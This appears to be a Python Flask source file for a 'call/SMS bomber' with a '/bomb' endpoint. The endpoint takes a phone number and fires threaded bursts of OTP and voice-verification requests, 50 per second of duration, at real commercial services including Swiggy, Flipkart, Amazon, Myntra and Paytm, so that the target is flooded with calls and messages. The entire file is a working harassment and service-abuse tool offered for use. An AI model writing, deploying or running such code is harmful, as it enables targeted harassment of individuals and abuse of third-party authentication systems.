# app.py
from flask import Flask, request, jsonify
import threading
import requests
import time
import random
from concurrent.futures import ThreadPoolExecutor

app = Flask(__name__)

# Your 50 API configs (paste all 50 here - truncated for brevity)
API_CONFIGS = [
    {"name": "Tata Capital Voice Call", "type": "call", "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "headers": {"Content-Type": "application/json"}, "data_template": '{"phone":"{phone}","isOtpViaCallAtLogin":"true"}'},
    {"name": "1MG Voice Call", "type": "call", "url": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data_template": '{"number":"{phone}","otp_on_call":true}'},
    {"name": "Swiggy Call Verification", "type": "call", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "headers": {"Content-Type": "application/json; charset=utf-8"}, "data_template": '{"mobile":"{phone}"}'},
    {"name": "Myntra Voice Call", "type": "call", "url": "https://www.myntra.com/gw/mobile-auth/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data_template": '{"mobile":"{phone}"}'},
    {"name": "Flipkart Voice Call", "type": "call", "url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data_template": '{"mobile":"{phone}"}'},
    {"name": "Amazon Voice Call", "type": "call", "url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data_template": "phone={phone}&action=voice_otp"},
    {"name": "Paytm Voice Call", "type": "call", "url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data_template": '{"phone":"{phone}"}'},
    # ... (add all 50 configs here - same format)
]

def send_request(config, phone):
    try:
        url = config["url"]
        data = config["data_template"].format(phone=phone)
        if config["method"] == "POST":
            resp = requests.post(url, headers=config["headers"], data=data, timeout=3)
        else:
            resp = requests.get(url, headers=config["headers"], timeout=3)
        return resp.status_code if 200 <= resp.status_code < 300 else None
    except:
        return None

@app.route('/bomb', methods=['POST'])
def bomb():
    phone = request.json.get('phone')
    duration = request.json.get('duration', 1)  # seconds
    
    total_requests = 50 * duration
    executor = ThreadPoolExecutor(max_workers=50)
    
    futures = []
    for i in range(total_requests):
        config = API_CONFIGS[i % len(API_CONFIGS)]
        futures.append(executor.submit(send_request, config, phone))
    
    results = [f.result() for f in futures]
    successful = [r for r in results if r is not None]
    
    return jsonify({"sent": len(successful), "target": phone})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8000, threaded=True)
